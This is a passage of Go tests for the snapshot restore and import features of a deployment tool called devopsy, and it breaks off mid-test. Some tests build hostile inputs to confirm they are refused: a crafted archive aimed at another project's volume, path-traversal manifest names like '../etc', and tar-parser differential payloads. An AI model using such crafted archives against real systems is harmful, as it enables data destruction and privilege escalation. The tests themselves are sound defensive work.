	if err := removeSnapshot(context.Background(), filepath.Join(base, "current"), p, ids[0]); err == nil || !strings.Contains(err.Error(), "mark") || !fileExists(filepath.Join(p.snaps, ids[0])) {
		t.Errorf("removed by hand beside a mark that does not read: %v", err)
	}
	// A release snapshot goes once its release is gone, never while whether it is does not
	// read.
	base = t.TempDir()
	p = snapshotPaths{base: base, snaps: filepath.Join(base, "snapshots"), mirror: filepath.Join(base, "snapshots", remote.SnapshotMirror)}
	for id, release := range map[string]string{"20261025000001": "20261024000001", "20261025000002": "20261024000002"} {
		write(t, filepath.Join(p.snaps, id, remote.SnapshotManifest), "format\t1\nkind\trelease\nrelease\t"+release+"\n", 0o600)
	}
	write(t, filepath.Join(base, "releases", "20261024000002", "devopsy-target.env"), "", 0o644)
	removed = nil
	if !pruneGone(p, remove) || !slices.Equal(removed, []string{"20261025000001"}) {
		t.Errorf("release snapshots pruned: %v", removed)
	}
	if err := os.RemoveAll(filepath.Join(base, "releases")); err != nil {
		t.Fatal(err)
	}
	write(t, filepath.Join(base, "releases"), "not a directory\n", 0o644)
	removed = nil
	if pruneGone(p, remove) || len(removed) != 0 {
		t.Errorf("with the releases not read, pruned %v", removed)
	}
}

// A sync's holder killed before it decided leaves its files for the next
// lock-taker to settle (its writers ended, the environment marked, which
// every stop under the release lock does first). A take then refuses,
// nothing stopped: the data may be half a copy, and a snapshot of it
// would restore as complete. A restore settles them too and clears what
// it settled once its data is in, so the next release goes through
// instead of finding the files and marking a complete restore's data as
// a sync's that did not complete.
func TestSnapshotSettlesLeftoverSync(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	base := filepath.Join(s.root, "shop", "prod")
	taken := filepath.Join(base, remote.SyncTakenFile)
	write(t, taken, "devopsy@one:prod 1.2\n", 0o644)
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshot")
	docker, _ := s.logs()
	if code == 0 || !strings.Contains(out, "did not complete") || strings.Contains(docker, " stop ") {
		t.Errorf("a take over a killed holder's files (%d):\n%s\n%s", code, out, docker)
	}
	write(t, taken, "devopsy@one:prod 1.2\n", 0o644)
	if out, code := s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes"); code != 0 || fileExists(taken) || fileExists(filepath.Join(base, remote.SyncIncompleteFile)) {
		t.Errorf("a restore over them (%d), its files left %v, marked %v:\n%s", code, fileExists(taken), fileExists(filepath.Join(base, remote.SyncIncompleteFile)), out)
	}
	if out, code := s.run(nil, "@prod", "--release"); code != 0 || strings.Contains(out, "did not complete") {
		t.Errorf("the release after a complete restore (%d):\n%s", code, out)
	}
}

// A take refused on a child whose data is from a sync that did not
// complete says what completes it, as every other refusal on a marked
// child does (--sync, or --reset: remote.ResetFix): it gave only "a
// snapshot of it would restore as complete", with no way out, where an
// import's or a restore's mark gets theirs. Found by hand (OrbStack,
// 2026-10-27: staging's holder killed mid-copy, then a take there).
func TestSnapshotRefusalOnSyncMarkSaysFix(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("dev's release (%d):\n%s", code, out)
	}
	write(t, filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile), remote.IncompleteLine("2026-10-27 12:55:45", "devopsy@one:prod", remote.IncompleteCopy, "the copy was cut", ""), 0o644)
	out, code := s.run(nil, "@dev", "--snapshot")
	if code == 0 || !strings.Contains(out, "did not complete") {
		t.Fatalf("a take on a marked child went through (%d):\n%s", code, out)
	}
	if !strings.Contains(out, "$ devopsy @dev --sync") || !strings.Contains(out, "--reset") {
		t.Errorf("a take refused on a child's partial sync names no way out (--sync, --reset):\n%s", out)
	}
}

// A --snapshots import killed outright (SIGKILL, a reboot) leaves its
// .import directory under the snapshots, gigabytes nothing lists: the
// next holder of the snapshot lock removes it, as it does a take's .tmp.
func TestSnapshotImportLeftover(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	left := filepath.Join(s.root, "shop", "prod", "snapshots", ".import.4242")
	write(t, filepath.Join(left, "20261025000000", remote.SnapshotManifest), "format\t1\nkind\tmanual\n", 0o600)
	if out, code := s.run(nil, "@prod", "--snapshot"); code != 0 {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	if fileExists(left) {
		t.Errorf("the killed import's directory left behind: %s", left)
	}
}

// A take killed outright after its stopped pass, before it bookmarked
// the release's images: the next take finishes its .tmp from the mirror
// when the manifest is there. What it finishes must restore (a snapshot
// without the release's images listing cannot), else it is no snapshot.
func TestSnapshotLeftoverWithoutListing(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	snaps := filepath.Join(s.root, "shop", "prod", "snapshots")
	left := remote.NextReleaseID(time.Now(), []string{m[1]})
	if out, err := exec.Command("cp", "-a", filepath.Join(snaps, m[1]), filepath.Join(snaps, left+".tmp")).CombinedOutput(); err != nil {
		t.Fatalf("%v %s", err, out)
	}
	os.Remove(filepath.Join(snaps, left+".tmp", images.ListFile))
	write(t, filepath.Join(snaps, remote.SnapshotMirror, remote.SnapshotComplete), left+"\n", 0o600)
	s.logs()
	if out, code := s.run(nil, "@prod", "--snapshot"); code != 0 {
		t.Fatalf("the take after it (%d):\n%s", code, out)
	}
	if !fileExists(filepath.Join(snaps, left)) {
		return
	}
	if out, code := s.run(nil, "@prod", "--snapshots", "restore", left, "--yes"); code != 0 {
		t.Errorf("the finished snapshot %s is listed but does not restore (%d):\n%s", left, code, out)
	}
}

// Without --with-env a restore names the keys of shared/.env that
// differ, never a value: a value over several lines (a key in PEM, its
// last base64 line padded with =) is one key, read as compose reads the
// file, and no line of it is printed.
func TestSnapshotRestoreEnvKeysOnly(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	env := filepath.Join(s.root, "shop", "prod", "shared", ".env")
	pem := func(secret string) string {
		return "TLS_KEY=\"-----BEGIN PRIVATE KEY-----\nMIIBVQIBADANBgkqhkiG9w0BAQEFAASCAT8wggE7AgEAAkEA" + secret + "==\n-----END PRIVATE KEY-----\"\n"
	}
	write(t, env, pem("oldSecretPart"), 0o600)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	write(t, env, pem("newSecretPart"), 0o600)
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes")
	if code != 0 {
		t.Fatalf("restore (%d):\n%s", code, out)
	}
	if strings.Contains(out, "SecretPart") || !strings.Contains(out, "differs from the environment's in TLS_KEY:") {
		t.Errorf("the keys that differ, as said:\n%s", out)
	}
}

// A --no-code restore that keeps shared/.env names the way to bring it
// back as a --no-code restore too: copied as said, the hint's command
// (--snapshots restore <id> --with-env) is a full restore, a new release
// made from the snapshot's code, where the operator restored the data
// alone (found by hand on an OrbStack server, 2026-10-27).
func TestSnapshotRestoreNoCodeEnvHint(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	env := filepath.Join(s.root, "shop", "prod", "shared", ".env")
	write(t, env, "DB_PASSWORD=old\n", 0o600)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	write(t, env, "DB_PASSWORD=new\n", 0o600)
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes")
	if code != 0 || !strings.Contains(out, "differs from the environment's in DB_PASSWORD") {
		t.Fatalf("--no-code restore (%d):\n%s", code, out)
	}
	if !regexp.MustCompile(`devopsy @\S+ --snapshots restore ` + m[1] + `\b.* --no-code`).MatchString(out) {
		t.Errorf("the --with-env hint of a --no-code restore is a full restore:\n%s", out)
	}
}

// A --no-code restore gives what it extracted into an owned entry to its
// owner by the current labels, as an import does: the tars carry the
// owners the files had when the snapshot was taken (another owner since,
// another server's), and the app runs as the label's.
func TestSnapshotRestoreNoCodeOwners(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	s.logs()
	// db owns its entry now (its UID changed since the snapshot).
	out, code = s.run([]string{"FAKE_DB_OWNER=10002:10002"}, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes")
	docker, _ := s.logs()
	owners := regexp.MustCompile(`run --rm --name devopsy-\S*owners\S* .*source=` + regexp.QuoteMeta(filepath.Join(s.mnt("prod"), "db")) + `,`)
	extract := strings.LastIndex(docker, "-extract-")
	if code != 0 || extract < 0 || !owners.MatchString(docker[extract:]) {
		t.Errorf("--no-code (%d): mnt/db not given to 10002:10002 after its extraction:\n%s\n%s", code, out, docker)
	}
}

// An imported snapshot is untrusted: its manifest's volume lines name the
// Docker volume a restore empties and extracts into as root, so one that
// is not this environment's own (another project's database) is refused,
// at the import or before anything stops, and that volume stays as it is.
func TestSnapshotImportForeignVolume(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	exported, errs, code := s.runIO(nil, nil, "@prod", "--snapshots", "export", m[1])
	if code != 0 {
		t.Fatalf("export (%d):\n%s", code, errs)
	}
	// The export, its manifest naming another project's volume for a key
	// no service mounts, with a tar of that key.
	var inner bytes.Buffer
	iw := tar.NewWriter(&inner)
	_ = iw.WriteHeader(&tar.Header{Name: "evil/", Typeflag: tar.TypeDir, Mode: 0o755})
	_ = iw.WriteHeader(&tar.Header{Name: "evil/x", Typeflag: tar.TypeReg, Mode: 0o644, Size: 2})
	_, _ = iw.Write([]byte("x\n"))
	_ = iw.Close()
	var crafted bytes.Buffer
	tw := tar.NewWriter(&crafted)
	for tr := tar.NewReader(bytes.NewReader(exported)); ; {
		h, err := tr.Next()
		if err == io.EOF {
			break
		}
		if err != nil {
			t.Fatal(err)
		}
		data, _ := io.ReadAll(tr)
		if h.Name == m[1]+"/manifest" {
			data = append(data, []byte("volume\tevil\tshop-other_db\n")...)
			h.Size = int64(len(data))
		}
		if err := tw.WriteHeader(h); err != nil {
			t.Fatal(err)
		}
		_, _ = tw.Write(data)
	}
	_ = tw.WriteHeader(&tar.Header{Name: m[1] + "/data/volume.evil.tar.zst", Typeflag: tar.TypeReg, Mode: 0o600, Size: int64(inner.Len())})
	_, _ = tw.Write(inner.Bytes())
	_ = tw.Close()
	precious := filepath.Join(s.log+".vol", "shop-other_db", "precious")
	write(t, precious, "another project's rows\n", 0o644)

	_, errs, code = s.runIO(nil, crafted.Bytes(), "@prod", "--snapshots", "import")
	im := regexp.MustCompile(`imported snapshot ` + m[1] + ` as ([0-9]{14})`).FindStringSubmatch(errs)
	if code != 0 || im == nil {
		return // refused at the import
	}
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshots", "restore", im[1], "--yes")
	docker, _ := s.logs()
	if !fileExists(precious) {
		t.Errorf("the restore (%d) emptied shop-other_db, another project's volume:\n%s\n%s", code, out, docker)
	}
}

// On a marked environment a --no-code restore clears the mark only by
// writing all of every service with data: one of its entries the
// snapshot does not hold (app's mnt/uploads, mounted since) keeps what
// the cut import half wrote, so the restore is refused, or the mark kept.
func TestSnapshotRestoreNoCodeMarkEntries(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	base := filepath.Join(s.root, "shop", "prod")
	write(t, filepath.Join(s.mnt("prod"), "uploads", "half.jpg"), "half\n", 0o644)
	mark := filepath.Join(base, remote.SyncIncompleteFile)
	write(t, mark, "2026-10-25 00:00:00\tapp\timport\tthe import of app did not complete\n", 0o644)
	write(t, s.log+".shop-prod", "FAKE_APP_MOUNT2=/uploads\n", 0o644)
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes")
	if code == 0 && !fileExists(mark) {
		t.Errorf("the mark cleared (%d), app's mnt/uploads as the cut import left it:\n%s", code, out)
	}
}

// An entry that is another kind now than the snapshot holds it (a
// directory where its tar has a file) cannot be extracted over: the
// directory is the container's mount point. A restore refuses it before
// anything stops, as an import does, rather than after its mark, where
// every restore again fails the same way with the services down.
func TestSnapshotRestoreEntryKind(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	write(t, s.log+".shop-prod", "FAKE_APP_MOUNT=/app.ini\n", 0o644)
	write(t, filepath.Join(s.mnt("prod"), "app.ini"), "[prod]\n", 0o644)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	if err := os.Remove(filepath.Join(s.mnt("prod"), "app.ini")); err != nil {
		t.Fatal(err)
	}
	write(t, filepath.Join(s.mnt("prod"), "app.ini", "conf.d"), "[now]\n", 0o644)
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes")
	docker, _ := s.logs()
	if code == 0 || strings.Contains(docker, " stop ") || fileExists(filepath.Join(s.root, "shop", "prod", remote.SyncIncompleteFile)) {
		t.Errorf("mnt/app.ini a directory, a file in the snapshot: not refused before stopping (%d):\n%s\n%s", code, out, docker)
	}
}

// A manifest naming an entry or a volume key that is no single name (an
// imported one is anyone's) is refused, so nothing becomes a path out of
// mnt.
func TestSnapshotManifestNames(t *testing.T) {
	t.Parallel()
	for _, line := range []string{"entry\t../etc\tdir", "entry\t.\tdir", "entry\ta/b\tdir", "volume\t..\tx_y", "volume\tdb x\tx_db"} {
		dir := t.TempDir()
		write(t, filepath.Join(dir, remote.SnapshotManifest), "format\t1\nkind\tmanual\n"+line+"\n", 0o600)
		if _, err := readManifest(dir); err == nil {
			t.Errorf("%q passed", line)
		}
	}
	dir := t.TempDir()
	write(t, filepath.Join(dir, remote.SnapshotManifest), "format\t1\nentry\tstorage\tdir\nvolume\tdb\tx_db\n", 0o600)
	if _, err := readManifest(dir); err != nil {
		t.Error(err)
	}
}

// A restore completes only once its run step started what it stopped:
// one whose run step fails, full or --no-code, stays marked (a shell
// killed between its data and its run step leaves the same), and the
// same restore again completes it, its mark and record gone.
func TestSnapshotRestoreRunFails(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	base := filepath.Join(s.root, "shop", "prod")
	for _, args := range [][]string{{"--no-code"}, {}} {
		out, code = s.run([]string{"FAKE_FAIL_DEPLOY=1"}, append([]string{"@prod", "--snapshots", "restore", m[1], "--yes"}, args...)...)
		mark := readString(filepath.Join(base, remote.SyncIncompleteFile))
		// The fake's deploy starts nothing, so only the first restore finds
		// services running to stop and record.
		if code == 0 || !strings.Contains(mark, "\t"+remote.IncompleteRestore+"\t") || len(args) > 0 && !fileExists(filepath.Join(base, syncState)) {
			t.Errorf("%v: a failed run step (%d) left mark %q, record %v:\n%s", args, code, mark, fileExists(filepath.Join(base, syncState)), out)
		}
		out, code = s.run(nil, append([]string{"@prod", "--snapshots", "restore", m[1], "--yes"}, args...)...)
		if code != 0 || fileExists(filepath.Join(base, remote.SyncIncompleteFile)) || fileExists(filepath.Join(base, syncState)) {
			t.Errorf("%v: the restore again (%d) left the mark or the record:\n%s", args, code, out)
		}
	}
}

// On a marked environment a full restore clears the mark only when the
// snapshot holds all of every service with data of the restored code, as
// --no-code refuses otherwise: an entry mounted at the take but not yet
// written (app's mnt/uploads) is not in the snapshot, so a full restore
// leaves what the cut import half wrote there, and must not run it under
// a cleared mark: refused, the mark kept, or the entry emptied.
func TestSnapshotRestoreMarkMissingEntry(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	write(t, s.log+".shop-prod", "FAKE_APP_MOUNT2=/uploads\n", 0o644)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	base := filepath.Join(s.root, "shop", "prod")
	if manifest := readString(filepath.Join(base, "snapshots", m[1], "manifest")); strings.Contains(manifest, "uploads") {
		t.Fatalf("the snapshot holds uploads, which did not exist:\n%s", manifest)
	}
	half := filepath.Join(s.mnt("prod"), "uploads", "half.jpg")
	write(t, half, "half\n", 0o644)
	mark := filepath.Join(base, remote.SyncIncompleteFile)
	write(t, mark, "2026-10-25 00:00:00\tapp\timport\tthe import of app did not complete\n", 0o644)
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes")
	if code == 0 && !fileExists(mark) && fileExists(half) {
		t.Errorf("the mark cleared (%d), app's mnt/uploads as the cut import left it:\n%s", code, out)
	}
}

// A full restore stops every service whose data it writes over: the
// restored code's services with data and the current release's. One that
// still mounts an entry the snapshot restores but carries no data label
// in the current release (db's went since the take) must stop too: else
// it runs on while its entry is emptied and extracted under it.
func TestSnapshotRestoreStopsCurrentWriter(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	// The current release's db has no data label now, and mounts mnt/db
	// as before; the snapshot's code has it with data.
	write(t, s.log+".current.shop-prod", "FAKE_DB=none\n", 0o644)
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes")
	docker, _ := s.logs()
	extract := strings.Index(docker, "-extract-")
	stopped := regexp.MustCompile(`compose .* stop ([^\n]* )?db(\n| )`)
	if code == 0 && (extract < 0 || !stopped.MatchString(docker[:extract])) {
		t.Errorf("mnt/db emptied and extracted (%d) with db running:\n%s\n%s", code, out, docker)
	}
}

// A snapshot's tar whose members the archive names ./storage/x (one made
// by hand, imported): the check reads them as storage's, and the restore
// extracts storage by that name alone, which GNU tar does not match
// against ./storage/x. The entry is emptied first, so the restore fails
// after its first write, the data gone from the entry, and every restore
// again fails the same way. Refused before anything stops, or extracted
// by the names the archive gives: never emptied for nothing.
func TestSnapshotImportDotForms(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	exported, errs, code := s.runIO(nil, nil, "@prod", "--snapshots", "export", m[1])
	if code != 0 {
		t.Fatalf("export (%d):\n%s", code, errs)
	}
	// storage's tar, its members named ./storage/...: the same files.
	var inner bytes.Buffer
	iw := tar.NewWriter(&inner)
	_ = iw.WriteHeader(&tar.Header{Name: "./storage/", Typeflag: tar.TypeDir, Mode: 0o755})
	_ = iw.WriteHeader(&tar.Header{Name: "./storage/file.txt", Typeflag: tar.TypeReg, Mode: 0o644, Size: 10})
	_, _ = iw.Write([]byte("from prod\n"))
	_ = iw.Close()
	var crafted bytes.Buffer
	tw := tar.NewWriter(&crafted)
	for tr := tar.NewReader(bytes.NewReader(exported)); ; {
		h, err := tr.Next()
		if err == io.EOF {
			break
		}
		if err != nil {
			t.Fatal(err)
		}
		data, _ := io.ReadAll(tr)
		if h.Name == m[1]+"/data/mnt.storage.tar.zst" {
			data = inner.Bytes()
			h.Size = int64(len(data))
		}
		if err := tw.WriteHeader(h); err != nil {
			t.Fatal(err)
		}
		_, _ = tw.Write(data)
	}
	_ = tw.Close()
	_, errs, code = s.runIO(nil, crafted.Bytes(), "@prod", "--snapshots", "import")
	im := regexp.MustCompile(`imported snapshot ` + m[1] + ` as ([0-9]{14})`).FindStringSubmatch(errs)
	if code != 0 || im == nil {
		return // refused at the import
	}
	file := filepath.Join(s.mnt("prod"), "storage", "file.txt")
	write(t, file, "changed\n", 0o644)
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshots", "restore", im[1], "--yes")
	docker, _ := s.logs()
	marked := fileExists(filepath.Join(s.root, "shop", "prod", remote.SyncIncompleteFile))
	switch {
	case code == 0 && readString(file) == "from prod\n":
	case code != 0 && !strings.Contains(docker, " stop ") && !marked:
	default:
		t.Errorf("restore (%d), storage/file.txt %q, marked %v:\n%s\n%s", code, readString(file), marked, out, docker)
	}
}

// An imported snapshot's data tar is stored as devopsy read and checked it: a tar GNU tar reads
// otherwise than archive/tar (a GNU.sparse.size record alone, members hidden in a file's bytes:
// a block device, a setuid root file, a link at a bind source) lands as its checked members
// alone, which is what a restore extracts. GNU tar where there is one (Linux's checks).
func TestSnapshotImportStoresWhatWasChecked(t *testing.T) {
	t.Parallel()
	if out, err := exec.Command("tar", "--version").Output(); err != nil || !strings.Contains(string(out), "GNU tar") {
		t.Skip("no GNU tar")
	}
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	exported, errs, code := s.runIO(nil, nil, "@prod", "--snapshots", "export", m[1])
	if code != 0 {
		t.Fatalf("export (%d):\n%s", code, errs)
	}
	inner := differingTars()["a GNU.sparse.size alone"]
	var crafted bytes.Buffer
	tw := tar.NewWriter(&crafted)
	for tr := tar.NewReader(bytes.NewReader(exported)); ; {
		h, err := tr.Next()
		if err == io.EOF {
			break
		}
		if err != nil {
			t.Fatal(err)
		}
		data, _ := io.ReadAll(tr)
		if h.Name == m[1]+"/data/mnt.storage.tar.zst" {
			data = inner
			h.Size = int64(len(data))
		}
		if err := tw.WriteHeader(h); err != nil {
			t.Fatal(err)
		}
		_, _ = tw.Write(data)
	}
	_ = tw.Close()
	_, errs, code = s.runIO(nil, crafted.Bytes(), "@prod", "--snapshots", "import")
	im := regexp.MustCompile(`imported snapshot ` + m[1] + ` as ([0-9]{14})`).FindStringSubmatch(errs)
	if code != 0 || im == nil {
		t.Fatalf("the import (%d):\n%s", code, errs)
	}
	// Stored compressed, as a take's: GNU tar lists it plain (the fakes' unzstd).
	stored := filepath.Join(s.root, "shop", "prod", "snapshots", im[1], "data", "mnt.storage.tar.zst")
	plain, err := exec.Command(filepath.Join(filepath.Dir(s.root), "bin", "unzstd"), stored).Output()
	if err != nil || bytes.Equal(plain, []byte(readString(stored))) {
		t.Fatalf("the stored tar, not zstd (%v)", err)
	}
	write(t, stored+".plain", string(plain), 0o600)
	listed, err := exec.Command("tar", "-tf", stored+".plain").CombinedOutput()
	if err != nil {
		t.Fatalf("GNU tar's listing: %v\n%s", err, listed)
	}
	if got := strings.Fields(string(listed)); !slices.Equal(got, []string{"storage/", "storage/blob", "storage/after"}) {
		t.Errorf("the stored tar holds, to GNU tar, %v", got)
	}
}

// A restore's release takes only its target lines and record from the
// snapshot: a mark the snapshot's release had, or one an imported
// snapshot carries, is never the new release's.
func TestSnapshotRestoreReleaseFiles(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	snap := filepath.Join(s.root, "shop", "prod", "snapshots", m[1])
	for _, f := range []string{remote.FailedFile, images.RolledBackFile, images.ForcedFile} {
		write(t, filepath.Join(snap, f), "", 0o600)
	}
	if out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes"); code != 0 {
		t.Fatalf("restore (%d):\n%s", code, out)
	}
	cur, _ := filepath.EvalSymlinks(filepath.Join(s.root, "shop", "prod", "current"))
	for _, f := range []string{remote.FailedFile, images.RolledBackFile, images.ForcedFile} {
		if fileExists(filepath.Join(filepath.Dir(cur), f)) {
			t.Errorf("the restored release has the snapshot's %s", f)
		}
	}
	if !fileExists(filepath.Join(filepath.Dir(cur), remote.TargetEnvFile)) || !fileExists(filepath.Join(filepath.Dir(cur), remote.RecordFile)) {
		t.Errorf("the restored release lacks its target lines or record")
	}
}

// A restored release's devopsy-target.env is the snapshot's config lines
// and commit with the current release's lines for where it runs, and no
// import of either: the snapshot's are another moment's or server's, the
// current release's another code's, and the restore reads its own.
//
// Restored into another target than the snapshot's own (another instance, another
// environment, a child's, another project's), the config lines are the restoring target's,
// computed from the snapshot's config as a release writes them, each under its origin: its
// instance's entry and none of the source's keys, its environment's own values, a pattern's
// for a child, whose parent lines stay the current release's, and no line a local config gave
// the source. Its own snapshot, whatever server it comes from, and one naming no target keep
// the snapshot's lines as they are, a local config's included.
func TestRestoredReleaseTargetEnv(t *testing.T) {
	t.Parallel()
	snap := "# Written by devopsy from the project's config, for the \"prod\" environment.\n# Do not edit: change the config and release again, or override in shared/.env.\n" +
		"COMPOSE_PROJECT_NAME='shop-prod'\nDEVOPSY_PROJECT='shop'\nDEVOPSY_INSTANCE=''\nDEVOPSY_ENVIRONMENT='prod'\nDEVOPSY_TARGET='vm2:prod'\n" +
		"DEVOPSY_RELEASE_COMMIT='aaaaaaa'\nEMPTY=''\n" + cli.OriginLine("defaults in config.yaml") + "\nWILDCARD='shop.example.com'\n" +
		cli.ImportedMarker + "\nMAIL='smtp.vm2.example.com'\n"
	current := "COMPOSE_PROJECT_NAME='shop-prod'\nDEVOPSY_PROJECT='shop'\nDEVOPSY_INSTANCE=''\nDEVOPSY_ENVIRONMENT='prod'\nDEVOPSY_TARGET='vm1:prod'\n" +
		"DEVOPSY_RELEASE_COMMIT='bbbbbbb'\n" + cli.OriginLine("environments: prod in config.yaml") + "\nONLY_NOW='x'\n" +
		cli.ImportedMarker + "\nEMPTY='imported'\nMAIL='smtp.vm1.example.com'\nWILDCARD='vm1.example.com'\n"

	tmp, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	rel := filepath.Join(tmp, "srv", "shop", "prod", "releases", "3")
	code := filepath.Join(rel, remote.CodeDir)
	write(t, filepath.Join(code, ".devopsy", "compose.yaml"), "services:\n  app:\n    image: x\n", 0o644)
	merged := mergeTargetEnv(snap, current)
	write(t, filepath.Join(rel, remote.TargetEnvFile), merged, 0o644)

	// As every command in the restored release reads it.
	names := []string{"WILDCARD", "EMPTY", "MAIL", "DEVOPSY_TARGET", "DEVOPSY_RELEASE_COMMIT", "ONLY_NOW"}
	_, vars, _, err := cli.TraceEnv(code, nil, names)
	if err != nil {
		t.Fatal(err)
	}
	type def struct{ level, value, origin string }
	got := map[string][]def{}
	for _, v := range vars {
		for _, d := range v.Defs {
			got[v.Name] = append(got[v.Name], def{d.Level(), d.Value, d.Origin})
		}
	}
	for name, want := range map[string][]def{
		"WILDCARD":               {{cli.LevelTarget, "shop.example.com", "defaults in config.yaml"}}, // the snapshot's config, its origin with it
		"EMPTY":                  {{cli.LevelTarget, "", ""}},                                        // even empty, and one written with no origin
		"MAIL":                   nil,                                                                // neither's import
		"DEVOPSY_TARGET":         {{cli.LevelTarget, "vm1:prod", ""}},                                // where it runs: the current release's
		"DEVOPSY_RELEASE_COMMIT": {{cli.LevelTarget, "aaaaaaa", ""}},                                 // the snapshot's commit
		"ONLY_NOW":               nil,                                                                // the current config's own value stays behind, its origin too
	} {
		if len(got[name]) != len(want) || (len(want) > 0 && got[name][0] != want[0]) {
			t.Errorf("%s in the restored release is %+v, want %+v", name, got[name], want)
		}
	}
	if strings.Count(merged, cli.OriginMarker) != 1 {
		t.Errorf("the restored release holds an origin of a line it dropped")
	}
	if t.Failed() {
		t.Logf("the restored release's %s:\n%s", remote.TargetEnvFile, strings.TrimRight(merged, "\n"))
	}

	// A snapshot of site1's prod, its code with it, and the releases it is restored into.
	snapDir := filepath.Join(tmp, "snapshots", "20261214101500")
	write(t, filepath.Join(snapDir, remote.CodeDir, ".devopsy", "config.yaml"), "project: shop\ninstances:\n  site1: {env: {SIZE: big, ONLY1: one}}\n  site2: {env: {SIZE: small}}\n"+
		"defaults:\n  mode: image\n  env: {REGION: eu, SIZE: medium}\nenvironments:\n  prod: {env: {LEVEL: prod}}\n  dev: {env: {LEVEL: dev, SIZE: tiny}}\n  \"mr-*\": {parent: prod, env: {KIND: review}}\n", 0o644)
	where := func(server, instance, env string) string {
		return "COMPOSE_PROJECT_NAME='shop-" + instance + "-" + env + "'\nDEVOPSY_PROJECT='shop'\nDEVOPSY_INSTANCE='" + instance + "'\nDEVOPSY_ENVIRONMENT='" + env + "'\nDEVOPSY_TARGET='" + server + ":" + instance + "/" + env + "'\n"
	}
	header := "# Written by devopsy from the project's config, for the \"prod\" environment.\n# Do not edit: change the config and release again, or override in shared/.env.\n"
	lines := "DEVOPSY_RELEASE_COMMIT='aaaaaaa'\n" + cli.OriginLine("environments: prod in config.yaml") + "\nLEVEL='prod'\n" + cli.OriginLine("environments: prod in config.local.yaml") + "\nLOCAL='mine'\n" +
